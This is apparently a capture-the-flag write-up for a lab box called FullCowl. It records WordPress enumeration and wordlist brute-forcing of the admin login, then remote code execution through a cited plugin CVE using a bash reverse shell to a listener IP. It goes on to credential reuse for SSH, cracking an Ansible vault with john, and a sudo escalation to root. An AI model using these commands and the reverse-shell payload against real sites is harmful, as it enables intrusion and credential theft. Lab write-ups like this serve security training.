# Writeup

```
➜  FullCowl nmap -Pn fullcowl.local
Starting Nmap 7.94SVN ( https://nmap.org ) at 2024-08-17 22:00 WIB
Nmap scan report for fullcowl.local (192.168.1.22)
Host is up (0.00091s latency).
Not shown: 998 closed tcp ports (conn-refused)
PORT   STATE SERVICE
22/tcp open  ssh
80/tcp open  http

Nmap done: 1 IP address (1 host up) scanned in 0.13 seconds
```

## Initial Access
```
➜  FullCowl wpscan --url http://fullcowl.local --force --enumerate u

----
[+] admin
 | Found By: Author Posts - Author Pattern (Passive Detection)
 | Confirmed By:
 |  Rss Generator (Passive Detection)
 |  Wp Json Api (Aggressive Detection)
 |   - http://fullcowl.local/index.php/wp-json/wp/v2/users/?per_page=100&page=1
 |  Author Id Brute Forcing - Author Pattern (Aggressive Detection)
 |  Login Error Messages (Aggressive Detection)

```

Create wordlists using cewl.
```
cewl http://fullcowl.local/ -d 2 -m 4 -w wl.txt
```

Brute WP using WPScan
```
[+] Performing password attack on Xmlrpc against 1 user/s
[SUCCESS] - admin / konduktivitas                                                                                                                                                           
Trying admin / nanopartikel Time: 00:00:08 <=====================================================                                                      > (1377 / 2754) 50.00%  ETA: ??:??:??

[!] Valid Combinations Found:
 | Username: admin, Password: konduktivitas
```

Login WP using admin:konduktivitas

RCE via CVE-2023-4724
- https://wpscan.com/vulnerability/48820f1d-45cb-4f1f-990d-d132bfc5536f/

```
http://fullcowl.local/wp-admin/admin.php?page=pmxe-admin-export

system("/bin/bash -c 'bash -i >& /dev/tcp/192.168.1.28/4443 0>&1'")
```

## Low User
Found user:
```
bejok:x:1001:1001::/home/bejok:/bin/sh
galagala:x:1002:1002:,,,:/home/galagala:/bin/bash
```

Found DB Password from wp-config.php
```
3Sv%09bsad#a
```

```
ssh bejok@fullcowl.local
```

## Privilege Escalation 

Find secrets.yml
```
bejok@fullcowl:~$ find / -iname *.yml 2>/dev/null
/home/ubuntu/secrets.yml
```

```
$ANSIBLE_VAULT;1.1;AES256
62336332343165373835313463356530353931306330393731333932613730643265346261316630
3634363535333433613631373533663534656639666339660a626336366165373132393937346638
63646237626235643863313261626363333361353563383437333531353336663330333361303065
3434633766343564360a656664393536323033613161303461333939356435643865613538633936
65383763343632346335343232633736623938613531666563623961636235663163613565383137
3534613139613732366639343563636231333733626334613030
```

Cracked, got galagala creds.
```
➜  FullCowl john x.hash --wordlist=/usr/share/wordlists/rockyou-utf8.txt
Using default input encoding: UTF-8
Loaded 1 password hash (ansible, Ansible Vault [PBKDF2-SHA256 HMAC-256 256/256 AVX2 8x])
Cost 1 (iteration count) is 10000 for all loaded hashes
Will run 16 OpenMP threads
Press 'q' or Ctrl-C to abort, almost any other key for status
0g 0:00:00:03 0.16% (ETA: 22:54:47) 0g/s 9293p/s 9293c/s 9293C/s sinaloa1..chitown1
dirgahayu        (ansi.yaml)     
1g 0:00:04:19 DONE (2024-08-17 22:28) 0.003857g/s 7165p/s 7165c/s 7165C/s dirt28..dipdap72
Use the "--show" option to display all of the cracked passwords reliably
Session completed. 
➜  FullCowl ansible-vault view ansi.yaml
Vault password: 
u: galagala / p: *2ndngxciD3gjs
```

Grab flag:
```
bejok@fullcowl:~$ su galagala
Password: 
galagala@fullcowl:/home/bejok$ sudo su
[sudo] password for galagala: 
root@fullcowl:/home/bejok# cd
root@fullcowl:~# ll
total 36
drwx------  5 root root 4096 Aug 17 14:23 ./
drwxr-xr-x 20 root root 4096 Aug 13 13:44 ../
lrwxrwxrwx  1 root root    9 Aug 17 07:17 .bash_history -> /dev/null
-rw-r--r--  1 root root 3106 Dec  5  2019 .bashrc
-rw-r--r--  1 root root   34 Aug 17 07:57 flag.txt
drwxr-xr-x  3 root root 4096 Aug 17 02:57 .local/
-rw-------  1 root root  625 Aug 17 14:23 .mysql_history
-rw-r--r--  1 root root  161 Dec  5  2019 .profile
drwxr-xr-x  3 root root 4096 Aug 13 13:53 snap/
drwx------  2 root root 4096 Aug 13 13:53 .ssh/
root@fullcowl:~# cat flag.txt 
0byteCTF{Deku_fr0m_zer0_to_Cl0wn}
root@fullcowl:~# 
```

